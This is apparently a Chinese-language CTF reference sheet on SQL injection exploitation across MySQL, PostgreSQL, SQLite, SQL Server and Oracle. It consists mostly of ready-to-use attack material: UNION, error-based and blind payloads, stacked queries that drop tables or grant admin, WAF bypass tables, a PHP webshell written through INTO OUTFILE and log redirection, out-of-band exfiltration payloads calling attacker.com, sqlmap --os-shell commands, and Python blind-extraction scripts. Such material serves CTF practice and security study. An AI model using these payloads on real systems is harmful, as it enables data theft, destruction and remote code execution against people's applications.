---
title: "CTF Web - SQL 注入深度利用"
categories:
  - web
topics:
  - "SQL injection"
  - "UNION"
  - "error-based"
  - "blind injection"
  - "stacked queries"
  - "second-order injection"
  - "WAF bypass"
signals:
  - "sqli"
  - "UNION SELECT"
  - "information_schema"
  - "SLEEP("
  - "sqlmap"
  - "id=1"
  - "order by"
load_when: "题目出现数据库查询参数、登录/搜索接口、报错回显或布尔与时间差异，怀疑存在 SQL 注入时。"
---
# CTF Web — SQL 注入深度利用

> **适用版本**: MySQL 5.7/8.0, PostgreSQL 12–17, SQLite 3.x, SQL Server 2016+, Oracle 11g–23c, sqlmap 1.8+
> **最后更新**: 2026-11-28
> **覆盖**: 联合/报错/布尔/时间盲注, 堆叠查询, 二次注入, 五大数据库方言, WAF 绕过, 写文件与提权链
> **参考**: PortSwigger SQLi, OWASP WSTG, HackTricks, PayloadsAllTheThings, sqlmap wiki

---

## Table of Contents
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
  - [注入点分类与判断顺序](#注入点分类与判断顺序)
  - [五大数据库方言差异](#五大数据库方言差异)
  - [联合注入](#联合注入)
  - [报错注入](#报错注入)
  - [布尔盲注与时间盲注](#布尔盲注与时间盲注)
  - [堆叠查询与二次注入](#堆叠查询与二次注入)
- [攻击链与解题流程](#攻击链与解题流程)
  - [Step 1：确认注入点与闭合方式](#step-1确认注入点与闭合方式)
  - [Step 2：判断数据库类型](#step-2判断数据库类型)
  - [Step 3：选择注入通道](#step-3选择注入通道)
  - [Step 4：取数据与落盘](#step-4取数据与落盘)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

---

## 识别与 Triage

SQL 注入题的入口通常是「一个参数直接拼进 SQL」：`?id=1`、`?sort=price`、登录表单、搜索框、`Cookie: uid=`。CTF 里比真实渗透更极端——有时过滤只挡 `UNION`，有时只挡空格，有时参数藏在 JSON body 或 `X-Forwarded-For` 里。

五分钟内要完成的事：

1. 给参数做「真/假」对照：`id=1` 与 `id=1'`，看是否 500、是否空白、是否报 SQL 语法错。
2. 用算术表达式验证求值：`id=2-1` 与 `id=1` 返回同一记录 → 参数进入了 SQL 表达式而不是被字符串化。
3. 试三种闭合：单引号、双引号、数字型（无引号）；每种都试 `-- -`、`#`、`;%00` 三种注释。
4. 看回显位置：列表页有几列、哪一列是字符串、报错是否被 `display_errors` 打开。
5. 记录 WAF 行为：是直接 403，还是把关键字替换为空（`UNunionION` 回显正常说明是替换而非拦截）。

| 观察到的现象 | 高概率结论 | 下一步 |
|--------------|-----------|--------|
| `'` 导致 500 / 语法错 | 字符串型注入，错误未屏蔽 | 走报错注入或联合 |
| `'` 无变化，`1 AND 1=1` / `1 AND 1=2` 有差异 | 数字型 + 布尔差异 | 布尔盲注 |
| 页面正常但响应时间随 `SLEEP` 变化 | 时间盲注，无回显 | 时间盲注脚本 |
| `ORDER BY 1` 正常、`ORDER BY 99` 报错 | 列数可枚举 | 联合注入 |
| 关键字被替换为空 | 黑名单替换型 WAF | 双写/内联注释 |
| 参数出现在 `LIMIT`、`ORDER BY` 后 | 不能 UNION，只能盲注或报错 | 布尔/时间 |

判断注入类型时不要只看一次响应：网络抖动会让时间盲注误判，务必同一 payload 连发 3 次取中位数。

---

## 核心知识点

### 注入点分类与判断顺序

按「回显能力」从强到弱排优先级，能联合就不要盲注：

| 类型 | 判定 payload | 数据出口 |
|------|--------------|----------|
| 联合注入 | `' ORDER BY 3-- -` 不报错，`ORDER BY 4` 报错 | 页面回显位 |
| 报错注入 | `' AND extractvalue(1,concat(0x7e,version()))-- -` | 错误信息 |
| 布尔盲注 | `' AND 1=1-- -` 与 `' AND 1=2-- -` 页面不同 | 真/假二值 |
| 时间盲注 | `' AND SLEEP(3)-- -` 延迟 | 响应时间 |
| 堆叠查询 | `'; SELECT 1-- -` 不报错 | 追加语句结果 |
| 二次注入 | 注册 `admin'-- -` 后修改资料触发 | 二次查询处 |

数字型与字符型的差别只在闭合：数字型 `id=1 AND 1=1`，字符型 `id=1' AND '1'='1`。若闭合猜测错误，后续所有 payload 都会失效，所以先用 `'`、`"`、`')`、`'))`、`%'` 逐个试。

### 五大数据库方言差异

| 能力 | MySQL | PostgreSQL | SQLite | SQL Server | Oracle |
|------|-------|------------|--------|------------|--------|
| 字符串拼接 | `CONCAT(a,b)` | `a \|\| b` | `a \|\| b` | `a + b` | `a \|\| b` |
| 注释 | `-- ` `#` `/**/` | `--` `/**/` | `--` `/**/` | `--` `/**/` | `--` `/**/` |
| 版本 | `VERSION()` | `version()` | `sqlite_version()` | `@@VERSION` | `SELECT banner FROM v$version` |
| 当前库 | `DATABASE()` | `current_database()` | `sqlite_master` 所在库 | `DB_NAME()` | `ORA_DATABASE_NAME` |
| 分页 | `LIMIT n,m` | `LIMIT n OFFSET m` | `LIMIT n OFFSET m` | `TOP n` / `OFFSET FETCH` | `ROWNUM` |
| 延时 | `SLEEP(3)` | `pg_sleep(3)` | 无，用重查询 | `WAITFOR DELAY` | `DBMS_LOCK.SLEEP(3)` |
| 元数据表 | `information_schema` | `information_schema` | `sqlite_master` | `information_schema` / `sys` | `all_tables` / `all_tab_columns` |
| 读文件 | `LOAD_FILE()` | `pg_read_file()` | 无原生 | `OPENROWSET(BULK)` | `UTL_FILE` |
| 写文件 | `INTO OUTFILE` | `COPY TO` | `ATTACH` + 写库 | `xp_cmdshell` / BCP | `UTL_FILE` |
| 命令执行 | UDF `sys_exec` | `COPY TO PROGRAM` | `load_extension()` | `xp_cmdshell` | `DBMS_JAVA` / `DBMS_SCHEDULER` |

方言判断的快速探针（按顺序发，命中即停）：

```sql
' AND 1=CONVERT(int,@@VERSION)-- -      -- SQL Server 命中则报转换错
' AND 1=CAST((SELECT version()) AS int)-- -  -- PostgreSQL 报 invalid input syntax
' AND extractvalue(1,concat(0x7e,version()))-- -  -- MySQL
' AND 1=(SELECT 1 FROM dual)-- -         -- Oracle 不报错，MySQL 报错
' AND 1=(SELECT sqlite_version())-- -    -- SQLite
```

### 联合注入

三步：定列数 → 找回显位 → 换数据。

```sql
-- 1. 列数：二分，报错即超出
' ORDER BY 1-- -
' ORDER BY 3-- -
' ORDER BY 4-- -          -- 报错 → 3 列

-- 2. 回显位：全部填 NULL 最稳，数字位可放函数
' UNION SELECT NULL,NULL,NULL-- -
' UNION SELECT 1,2,3-- -   -- 页面出现 2/3 → 这两列可回显

-- 3. 取库表列
' UNION SELECT 1,database(),3-- -
' UNION SELECT 1,group_concat(table_name),3 FROM information_schema.tables WHERE table_schema=database()-- -
' UNION SELECT 1,group_concat(column_name),3 FROM information_schema.columns WHERE table_name='users'-- -
' UNION SELECT 1,group_concat(username,0x3a,password),3 FROM users-- -
```

跨库聚合的方言写法：

```sql
-- MySQL：默认 1024 字节截断
SET SESSION group_concat_max_len=100000;
SELECT group_concat(table_name) FROM information_schema.tables;

-- PostgreSQL
SELECT string_agg(table_name,',') FROM information_schema.tables;

-- SQLite
SELECT group_concat(name) FROM sqlite_master WHERE type='table';

-- SQL Server：FOR XML PATH 拼接
SELECT STUFF((SELECT ','+name FROM sys.databases FOR XML PATH('')),1,1,'');

-- Oracle：LISTAGG 或 XMLAGG
SELECT LISTAGG(table_name,',') WITHIN GROUP (ORDER BY table_name) FROM all_tables;
```

### 报错注入

报错注入的本质是「让数据库把子查询结果拼进一个必然失败的表达式」。MySQL 常用：

```sql
' AND extractvalue(1,concat(0x7e,(SELECT database())))-- -
' AND updatexml(1,concat(0x7e,(SELECT user())),1)-- -
' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT((SELECT version()),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)-- -
' AND EXP(~(SELECT * FROM (SELECT version())a))-- -
```

`extractvalue`/`updatexml` 回显上限约 32 字符，长数据要 `SUBSTR` 分段：

```sql
' AND extractvalue(1,concat(0x7e,SUBSTR((SELECT group_concat(table_name) FROM information_schema.tables WHERE table_schema=database()),1,30)))-- -
```

其他数据库：

```sql
-- PostgreSQL：类型转换报错带原文
' AND 1=CAST((SELECT current_database()) AS int)-- -
' AND 1=(SELECT 1/(CASE WHEN (SELECT 1)=1 THEN 0 ELSE 1 END))-- -

-- SQL Server
' AND 1=CONVERT(int,(SELECT DB_NAME()))-- -

-- Oracle
' AND 1=CTXSYS.DRITHSX.SN(1,(SELECT banner FROM v$version WHERE ROWNUM=1))-- -
```

报错注入被 `display_errors=Off` 屏蔽时，错误会进日志而非响应；此时改用布尔或时间通道，不要死磕。

### 布尔盲注与时间盲注

布尔盲注把数据编码成「页面是否相同」：

```sql
' AND SUBSTR((SELECT database()),1,1)='c'-- -
' AND ASCII(SUBSTR((SELECT database()),1,1))>100-- -
' AND (SELECT COUNT(*) FROM users)>0-- -
```

时间盲注把数据编码成「是否延迟」：

```sql
-- MySQL
' AND IF(SUBSTR((SELECT database()),1,1)='c',SLEEP(3),0)-- -
' AND SLEEP(3)-- -                                  -- 先确认延时可用
' AND IF((SELECT COUNT(*) FROM users)>0,SLEEP(3),0)-- -

-- PostgreSQL
' AND (SELECT 1 FROM pg_sleep(3))-- -
'; SELECT CASE WHEN (1=1) THEN pg_sleep(3) ELSE pg_sleep(0) END-- -

-- SQL Server
'; IF (1=1) WAITFOR DELAY '0:0:3'-- -
'; IF (SELECT COUNT(*) FROM users)>0 WAITFOR DELAY '0:0:3'-- -

-- Oracle
' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a',3)-- -
' AND 1=(SELECT 1 FROM (SELECT DBMS_LOCK.SLEEP(3) FROM dual))-- -

-- SQLite：无 sleep，用重查询制造延迟
' AND 1=randomblob(100000000)-- -
' AND 1=(SELECT COUNT(*) FROM sqlite_master a,sqlite_master b,sqlite_master c)-- -
```

盲注的判断阈值要按基线校准：先测 10 次正常请求的 P95，再把 `SLEEP` 设为基线的 5–10 倍；每次判定重复 2–3 次，避免把网络抖动当命中。

### 堆叠查询与二次注入

堆叠查询能否生效取决于驱动，不取决于数据库：

| 组合 | 是否支持 `;` 多语句 |
|------|---------------------|
| PHP `mysql_query` | 否 |
| PHP `mysqli_multi_query` | 是 |
| PHP PDO 模拟预处理（默认） | 是 |
| PHP PDO 原生预处理 | 否 |
| Python `pymysql` 默认 | 否（需 `client_flag=CLIENT.MULTI_STATEMENTS`） |
| Java JDBC `allowMultiQueries=true` | 是 |
| SQL Server / PostgreSQL 原生 | 是（PG 的 `PQexec` 支持） |

```sql
'; UPDATE users SET role='admin' WHERE username='guest'-- -
'; INSERT INTO users(username,password) VALUES('x','x')-- -
'; DROP TABLE users-- -
```

二次注入是「存进去时被转义、取出来再拼接时没转义」：注册用户名 `admin'-- -`，数据落库时 `'` 被转义成 `\'` 存成字面量；修改密码时程序 `SELECT * FROM users WHERE username='admin'-- -'`，注释掉后半句，直接改到 `admin` 的密码。识别信号是「输入处过滤严格、功能处却出现异常」——重点审计改密、改邮箱、导出、`UPDATE ... WHERE username='$name'`。

---

## 攻击链与解题流程

### Step 1：确认注入点与闭合方式

```bash
# 基准
curl -s "http://t/?id=1" -o base.html
curl -s "http://t/?id=1'" -o q.html

# 数字型：2-1 与 1 同页
curl -s "http://t/?id=2-1" | diff - base.html && echo "numeric injectable"

# 字符型：闭合 + 注释三连
for p in "1'-- -" "1'--" "1'#" "1';%00" '1"-- -'; do
  printf '%-12s ' "$p"; curl -s -o /dev/null -w '%{http_code}\n' --get --data-urlencode "id=$p" "http://t/"
done
```

`#` 在 URL 里是 fragment 分隔符，必须写成 `%23`；`-- ` 末尾的空格不能省，否则 MySQL 不认注释。

### Step 2：判断数据库类型

先看报错文本（`You have an error in your SQL syntax` 是 MySQL/MariaDB，`unterminated quoted string` 是 PostgreSQL，`Incorrect syntax near` 是 SQL Server，`ORA-00933` 是 Oracle）。报错被关时用上面的探针 SQL，或看默认页面特征：`X-Powered-By: PHP` 只说明后端语言，不代表数据库。

```bash
# 用响应差异做方言判定（布尔通道）
curl -s "http://t/?id=1 AND 1=CONVERT(int,@@VERSION)-- -" | grep -qi "error\|500" && echo "MSSQL"
curl -s "http://t/?id=1 AND extractvalue(1,1)-- -" | grep -qi "XPATH" && echo "MySQL"
```

### Step 3：选择注入通道

按优先级：联合 → 报错 → 布尔 → 时间。列数不确定时先 `ORDER BY` 二分；`ORDER BY` 被过滤就 `UNION SELECT 1-- -`、`UNION SELECT 1,2-- -` 逐个加列直到不报错。

### Step 4：取数据与落盘

拿到库名后按 `库 → 表 → 列 → 数据` 四级推进；flag 常在 `flag`、`flags`、`secret`、`ctf` 这类表里，也可能在文件系统（`/flag`）而不是数据库。

```sql
-- 找 flag 表
' UNION SELECT 1,group_concat(table_name),3 FROM information_schema.tables WHERE table_schema=database()-- -
-- 找列
' UNION SELECT 1,group_concat(column_name),3 FROM information_schema.columns WHERE table_name=0x666c6167-- -
-- 取数据
' UNION SELECT 1,group_concat(flag),3 FROM flag-- -
```

写文件拿 shell（需 `FILE` 权限且 `secure_file_priv` 允许）：

```sql
' UNION SELECT '<?php system($_GET[c]);?>',2,3 INTO OUTFILE '/var/www/html/s.php'-- -
-- secure_file_priv 非空时只能写到指定目录，先读它：
' UNION SELECT 1,@@secure_file_priv,3-- -
-- 日志落盘（无需 FILE 权限，需 SUper）
SET global general_log_file='/var/www/html/s.php';
SET global general_log=on;
SELECT '<?php system($_GET[c]);?>';
```

---

## 常见变体与绕过

### 关键字与空格绕过

| 过滤对象 | 绕过写法 |
|----------|----------|
| 空格 | `/**/`、`%09`、`%0a`、`%0c`、`%a0`、括号包裹 `UNION(SELECT(1),2)` |
| `UNION SELECT` | `UNION/**/SELECT`、`/*!50000UNION*/ SELECT`、`UnIoN SeLeCt`、`UNION%0ASELECT` |
| 单引号 | `0x61646d696e` 十六进制、`CHAR(97,100,109,105,110)`、`CONCAT(0x61,0x64)` |
| `=` | `LIKE`、`REGEXP`、`IN`、`BETWEEN`、`>`、`<` |
| `AND`/`OR` | `&&`、`\|\|`、`XOR`、`NOT` |
| 注释符 | `#`、`-- -`、`;%00`、`/*!*/` |
| `information_schema` | `/*!50000information_schema*/`、大小写混写、`sys.` 库替代 |
| `SLEEP` | `BENCHMARK(5000000,MD5(1))`、笛卡尔积重查询 |
| 逗号 | `LIMIT 1 OFFSET 0` 代替 `LIMIT 0,1`；`SUBSTR(x FROM 1 FOR 1)` |

双写绕过的原理是「替换只做一次」：`UNunionION` 被替换掉中间的 `union` 后，剩下的字符重新拼成 `UNION`。判断方法是发 `UNunionION SELSELECTECT`，若返回正常说明是字符串替换而非正则拦截。

### 传输层绕过

```http
POST /api/query HTTP/1.1
Host: t
Content-Type: application/json

{"id":"1 UNION SELECT 1,2,3-- -"}
```

- 参数换个位置：`Cookie`、`X-Forwarded-For`、`User-Agent`、`Referer` 常被直接拼进日志表或审计表。
- `Content-Type: multipart/form-data` 或 `application/x-www-form-urlencoded` 互换，绕只解析一种格式的 WAF。
- HTTP 参数污染：`?id=1&id=1' UNION SELECT...`，看后端取第一个还是最后一个。
- 分块传输（`Transfer-Encoding: chunked`）把 payload 拆开，绕基于单包匹配的设备。
- 二次编码：`%2527` 在服务端解码两次时变成 `'`。

### 无回显与外带

```sql
-- MySQL：Windows UNC 路径触发 DNS
' UNION SELECT LOAD_FILE(CONCAT('\\\\',(SELECT database()),'.attacker.com\\a'))-- -

-- PostgreSQL：dblink 外带
' UNION SELECT * FROM dblink('host=attacker.com dbname=x','SELECT 1')-- -

-- Oracle：UTL_HTTP
' UNION SELECT UTL_HTTP.REQUEST('http://attacker.com/'||(SELECT banner FROM v$version WHERE ROWNUM=1)) FROM dual-- -
```

外带比时间盲注快一个数量级，但要求数据库主机能出网；CTF 容器常禁出网，此时仍回到时间盲注。

---

## 工具与脚本模板

### sqlmap 常用组合

```bash
# 基础枚举
sqlmap -u "http://t/?id=1" --batch --dbs
sqlmap -u "http://t/?id=1" --batch -D ctf -T flag --dump

# 带 Cookie / 从请求文件读（推荐，能保留 header 与 body）
sqlmap -r req.txt --batch --level 5 --risk 3 -p id

# 指定技术：B 布尔 E 报错 U 联合 S 堆叠 T 时间 Q 内联
sqlmap -u "http://t/?id=1" --technique=BEU --batch

# WAF 绕过
sqlmap -u "http://t/?id=1" --tamper=space2comment,between,randomcase,charencode --batch

# 文件与命令
sqlmap -u "http://t/?id=1" --file-read=/flag --batch
sqlmap -u "http://t/?id=1" --os-shell --batch

# 限速，避免把题目打挂
sqlmap -u "http://t/?id=1" --delay=1 --threads=1 --timeout=10 --retries=2
```

`--level 5 --risk 3` 会尝试 `OR` 型 payload，可能改坏数据；CTF 靶机可接受，真实目标慎用。

### 手注脚本：布尔二分

```python
import requests, string, sys

URL = "http://t/"
S = requests.Session()
S.headers.update({"Cookie": "session=..."})

def cond(payload):
    r = S.get(URL, params={"id": "1' AND (%s)-- -" % payload}, timeout=10)
    return "Hello admin" in r.text          # 换成题目的真/假特征

def extract(sql, maxlen=64):
    out = ""
    for pos in range(1, maxlen + 1):
        lo, hi = 32, 126
        while lo < hi:                       # 二分 ASCII
            mid = (lo + hi) // 2
            if cond("ASCII(SUBSTR((%s),%d,1))>%d" % (sql, pos, mid)):
                lo = mid + 1
            else:
                hi = mid
        if lo == 32:
            break
        out += chr(lo)
    return out

if __name__ == "__main__":
    print("[db]  ", extract("SELECT database()"))
    print("[tbl] ", extract("SELECT group_concat(table_name) FROM information_schema.tables WHERE table_schema=database()"))
    print("[flag]", extract("SELECT flag FROM flag LIMIT 1"))
```

### 手注脚本：时间盲注

```python
import requests, time

def hit(sql, delay=3):
    t0 = time.time()
    requests.get("http://t/", params={"id": "1' AND IF((%s),SLEEP(%d),0)-- -" % (sql, delay)}, timeout=delay * 3)
    return time.time() - t0 >= delay * 0.8

def dump(sql, n=40):
    s = ""
    for i in range(1, n + 1):
        for c in range(32, 127):
            if any(hit("ASCII(SUBSTR((%s),%d,1))=%d" % (sql, i, c)) for _ in range(2)):
                s += chr(c)
                break
    return s

print(dump("SELECT flag FROM flag LIMIT 1"))
```

时间盲注的瓶颈是请求数：40 字符 × 95 候选 × 3 次 = 上万个请求。先用 `LENGTH()` 拿长度，再用二分（每字符 7 次）替代线性扫描。

---

## 易错点与验证

| 现象 | 原因 | 处理 |
|------|------|------|
| `'` 无任何变化 | 参数被强转 `(int)` 或走了 ORM 绑定 | 换参数、换位置（header/cookie）、找二次注入 |
| `UNION` 报列数不符 | 列数猜错或类型不兼容 | 先用 `NULL` 占位，再逐位替换 |
| `ORDER BY` 报错但 `UNION` 正常 | 注入点在 `LIMIT` 后，不支持 `ORDER BY` 子句 | 直接 `UNION SELECT` 试列数 |
| 时间盲注全是「命中」 | 网络抖动或基线未测 | 提高延迟、重复判定、取中位数 |
| `extractvalue` 无回显 | 错误被 `display_errors=Off` | 改布尔/时间，或读日志 |
| 写文件失败 | `secure_file_priv` 限制或无 `FILE` 权限 | 读 `@@secure_file_priv`，改日志落盘 |
| `#` 之后内容丢失 | URL 中 `#` 被当 fragment | 编码为 `%23` |
| `--` 注释无效 | 缺少尾部空格 | 写 `-- -` 或 `--%20` |
| 数据被截断 | `group_concat_max_len` 默认 1024 | `SET SESSION` 或分段 `SUBSTR` |
| 中文/二进制乱码 | 字符集与连接排序规则不一致 | `CONVERT(x USING utf8mb4)`、`HEX()` |

验证顺序：先用 `SELECT 1` 证明表达式求值，再用 `SELECT database()` 证明子查询可执行，最后才取业务数据。每一步都保留原始响应，便于区分「payload 错」与「数据不存在」。

---

## 进阶方向

- NoSQL 注入：MongoDB 的 `$ne`、`$regex`、`$where`，见 `references/web-agent.md` 与 OWASP WSTG NoSQL 章节。
- ORM 注入：Hibernate HQL、Django ORM 的 `extra()`/`raw()`、Sequelize 的 `where` 对象注入。
- OOB 与 DNS 日志分析：自建权威 DNS，把 `database()` 拼进子域名，按 TTL 与时间排序还原数据。
- SQLi → 提权：MySQL UDF（`sys_exec`）、MSSQL `xp_cmdshell`、PostgreSQL `COPY TO PROGRAM`、Oracle `DBMS_JAVA`。
- 与文件包含组合：SQLi 写 session/日志文件，再 LFI 包含，形成完整链。

---

## 参考来源

- [PortSwigger — SQL injection](https://portswigger.net/web-security/sql-injection) — 访问于 2026-11-28
- [PortSwigger — SQL injection cheat sheet](https://portswigger.net/web-security/sql-injection/cheat-sheet) — 访问于 2026-11-28
- [PortSwigger — Blind SQL injection](https://portswigger.net/web-security/sql-injection/blind) — 访问于 2026-11-28
- [OWASP WSTG — Testing for SQL Injection](https://wstg.owasp.org/latest/11-Injection/04-SQL_Injection/) — 访问于 2026-11-28
- [HackTricks — SQL injection](https://github.com/HackTricks-wiki/hacktricks/blob/master/src/pentesting-web/sql-injection/README.md) — 访问于 2026-11-28
- [PayloadsAllTheThings — SQL Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/SQL%20Injection) — 访问于 2026-11-28
- [sqlmap wiki — Usage](https://github.com/sqlmapproject/sqlmap/wiki/Usage) — 访问于 2026-11-28
- [MySQL 8.0 Reference — SELECT ... INTO](https://dev.mysql.com/doc/refman/8.0/en/select-into.html) — 访问于 2026-11-28
- [PostgreSQL — COPY](https://www.postgresql.org/docs/current/sql-copy.html) — 访问于 2026-11-28
- [Microsoft Learn — xp_cmdshell](https://learn.microsoft.com/en-us/sql/relational-databases/system-stored-procedures/xp-cmdshell-transact-sql) — 访问于 2026-11-28
